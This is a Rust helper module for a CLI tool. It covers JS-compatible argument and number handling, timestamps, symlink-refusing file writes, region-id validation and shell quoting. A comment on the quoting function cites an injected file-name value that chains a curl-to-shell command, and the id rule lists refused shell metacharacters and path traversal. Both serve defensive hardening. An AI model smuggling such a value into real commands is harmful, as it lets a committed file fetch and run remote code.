//! Shared helpers for the comp-fidelity verb orchestrators: JS-faithful arg
//! parsing, number-to-JSON, `toFixed`, ISO timestamps, and small fs helpers.

use impeccable_comp::jsnum;
use serde_json::Value;

/// `arg('name')`: the token after `--name`, unless it is another flag.
pub fn arg<'a>(argv: &'a [String], name: &str) -> Option<&'a str> {
    let needle = format!("--{name}");
    let i = argv.iter().position(|a| a == &needle)?;
    match argv.get(i + 1) {
        Some(v) if !v.starts_with("--") => Some(v.as_str()),
        _ => None,
    }
}

/// `arg('name', fallback)`.
pub fn arg_or<'a>(argv: &'a [String], name: &str, fallback: &'a str) -> &'a str {
    arg(argv, name).unwrap_or(fallback)
}

/// `flag('name')`: `--name` is present anywhere in argv.
pub fn flag(argv: &[String], name: &str) -> bool {
    let needle = format!("--{name}");
    argv.iter().any(|a| a == &needle)
}

/// JS `Number(str)` / `parseFloat` returning a fallback on non-finite parse.
pub fn parse_f64(s: &str, fallback: f64) -> f64 {
    // JS parseFloat: leading numeric prefix. jsnum has parse_float? use trim+parse.
    let t = s.trim();
    match t.parse::<f64>() {
        Ok(v) => v,
        Err(_) => {
            // JS parseFloat scans a leading numeric prefix.
            let mut end = 0;
            let bytes = t.as_bytes();
            let mut seen_dot = false;
            let mut seen_e = false;
            for (i, &b) in bytes.iter().enumerate() {
                let ok = b.is_ascii_digit()
                    || (b == b'-' && i == 0)
                    || (b == b'+' && i == 0)
                    || (b == b'.' && !seen_dot)
                    || ((b == b'e' || b == b'E') && !seen_e && i > 0);
                if b == b'.' {
                    seen_dot = true;
                }
                if b == b'e' || b == b'E' {
                    seen_e = true;
                }
                if ok {
                    end = i + 1;
                } else {
                    break;
                }
            }
            t[..end].parse::<f64>().unwrap_or(fallback)
        }
    }
}

/// `JSON.stringify`-faithful numeric value: an integral, finite f64 becomes a
/// JSON integer (no trailing `.0`), a fractional one a float, a non-finite one
/// `null` (JS `JSON.stringify(NaN|Infinity) === "null"`).
pub fn num(v: f64) -> Value {
    if !v.is_finite() {
        return Value::Null;
    }
    if v.fract() == 0.0 && v.abs() < 9.007_199_254_740_992e15 {
        return Value::Number((v as i64).into());
    }
    match serde_json::Number::from_f64(v) {
        Some(n) => Value::Number(n),
        None => Value::Null,
    }
}

/// `Math.round(v * 10000) / 10000`, as a JSON number.
pub fn r4(v: f64) -> Value {
    num(jsnum::round_fixed(v, 4))
}

/// The rounded f64 behind [`r4`], for arithmetic that then feeds another calc.
pub fn r4f(v: f64) -> f64 {
    jsnum::round_fixed(v, 4)
}

/// `v.toFixed(digits)`.
pub fn to_fixed(v: f64, digits: usize) -> String {
    jsnum::to_fixed(v, digits)
}

/// `Math.round(v)`.
pub fn round(v: f64) -> f64 {
    jsnum::round(v)
}

/// `str.padEnd(n)` (space pad on the right, no truncation).
pub fn pad_end(s: &str, n: usize) -> String {
    if s.chars().count() >= n {
        s.to_string()
    } else {
        format!("{s}{}", " ".repeat(n - s.chars().count()))
    }
}

/// `str.padStart(n)` (space pad on the left, no truncation).
pub fn pad_start(s: &str, n: usize) -> String {
    if s.chars().count() >= n {
        s.to_string()
    } else {
        format!("{}{s}", " ".repeat(n - s.chars().count()))
    }
}

/// `new Date().toISOString()`.
pub fn iso_now() -> String {
    let ms = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis() as i64)
        .unwrap_or(0);
    iso_from_ms(ms)
}

fn iso_from_ms(ms: i64) -> String {
    let secs = ms.div_euclid(1000);
    let millis = ms.rem_euclid(1000);
    let days = secs.div_euclid(86400);
    let sod = secs.rem_euclid(86400);
    let (y, m, d) = civil_from_days(days);
    format!(
        "{y:04}-{m:02}-{d:02}T{:02}:{:02}:{:02}.{millis:03}Z",
        sod / 3600,
        (sod % 3600) / 60,
        sod % 60
    )
}

fn civil_from_days(z: i64) -> (i64, u32, u32) {
    let z = z + 719468;
    let era = if z >= 0 { z } else { z - 146096 } / 146097;
    let doe = (z - era * 146097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    (if m <= 2 { y + 1 } else { y }, m, d)
}

/// A JSON value interpolated the way JS does in a template literal (`${v}`):
/// numbers bare (integers without `.0`), strings raw, null as `null`.
pub fn fmt_value(v: &Value) -> String {
    match v {
        Value::Number(n) => n.to_string(),
        Value::String(s) => s.clone(),
        Value::Bool(b) => b.to_string(),
        Value::Null => "null".to_string(),
        other => other.to_string(),
    }
}

/// `JSON.stringify(value, null, 2)` plus JS's leading-`\n`-free, no-trailing
/// behavior. serde_json's pretty printer matches JS 2-space indentation.
pub fn json_pretty(value: &Value) -> String {
    serde_json::to_string_pretty(value).unwrap_or_default()
}

/// `std::fs::write` for a file that the engine names itself or puts beside others: never through a link, which a checkout can hold
/// in its place (impeccable#171).
pub(crate) fn write_file(path: &std::path::Path, bytes: impl AsRef<[u8]>) -> std::io::Result<()> {
    if std::fs::symlink_metadata(path).is_ok_and(|m| m.is_symlink()) {
        return Err(std::io::Error::new(std::io::ErrorKind::InvalidInput, "it is a link, and nothing is written through one"));
    }
    std::fs::write(path, bytes)
}

/// `write_file` for what a verb then says it wrote, with the folder made first. A dropped error ended in a message of success where a
/// folder stands in the place of the file, the file is read-only or the disk is full (impeccable#171, S6).
pub(crate) fn write_out(path: &std::path::Path, bytes: impl AsRef<[u8]>) -> std::io::Result<()> {
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent)?;
    }
    write_file(path, bytes)
}

/// What `names_a_file` asks of a region id, as `--help`, the schema and the refusal say it.
pub(crate) const ID_RULE: &str = "an id is not empty, `.` or `..`, has at most 200 bytes, and holds no control character and none of / \\ : ; | & $ ` < > \" ' ( ) * ?";

/// Whether a region id can name a file: the spec comes with the checkout, and `../../logo` leaves the output folder. The engine
/// also prints ids in commands for the agent, so what a shell gives a meaning to is refused too.
pub(crate) fn names_a_file(id: &str) -> Result<(), String> {
    let is_plain = !id.is_empty() && id.len() <= 200 && id != "." && id != ".." && !id.chars().any(|c| "/\\:;|&$`<>\"'()*?".contains(c) || c.is_control());
    if is_plain { return Ok(()); }
    Err(format!("region id {} cannot name a file: {ID_RULE}. Correct it in the regions file and re-run comp-spec --regions", impeccable_context::links::quoted(id)))
}

/// `value`, which can come from a committed file, as one argument of a command that is printed for the agent to run: `a;curl x|sh.png`
/// was the end of the command and another one (impeccable#171, S4). A plain path stays as it is. On Windows it is quoted for PowerShell,
/// and a `\\` is no plain character, as Git Bash takes it away; cmd.exe knows no single quotes and is not served.
pub(crate) fn shell_arg(value: &str) -> String {
    let value = impeccable_context::links::one_line(value);
    let is_plain = |b: u8| b.is_ascii_alphanumeric() || matches!(b, b'/' | b'.' | b'_' | b'-' | b':');
    if value.bytes().all(is_plain) {
        return value;
    }
    if cfg!(windows) {
        // A single-quoted literal of PowerShell, without the call. What it doubles ends no string in a sh either.
        return impeccable_common::launcher::powershell_call(&value).trim_start_matches("& ").to_string();
    }
    format!("'{}'", value.replace('\'', "'\\''"))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn to_fixed_forwards_clamped_digit_count() {
        // Written out, not computed with a count of 100: that goes through the same clamp (impeccable#68).
        let to_100_places = format!("0.1000000000000000055511151231257827021181583404541015625{}", "0".repeat(45));
        for d in [100, 101, 1100, 1101, usize::MAX] {
            assert_eq!(to_fixed(0.1, d), to_100_places);
        }
    }
}
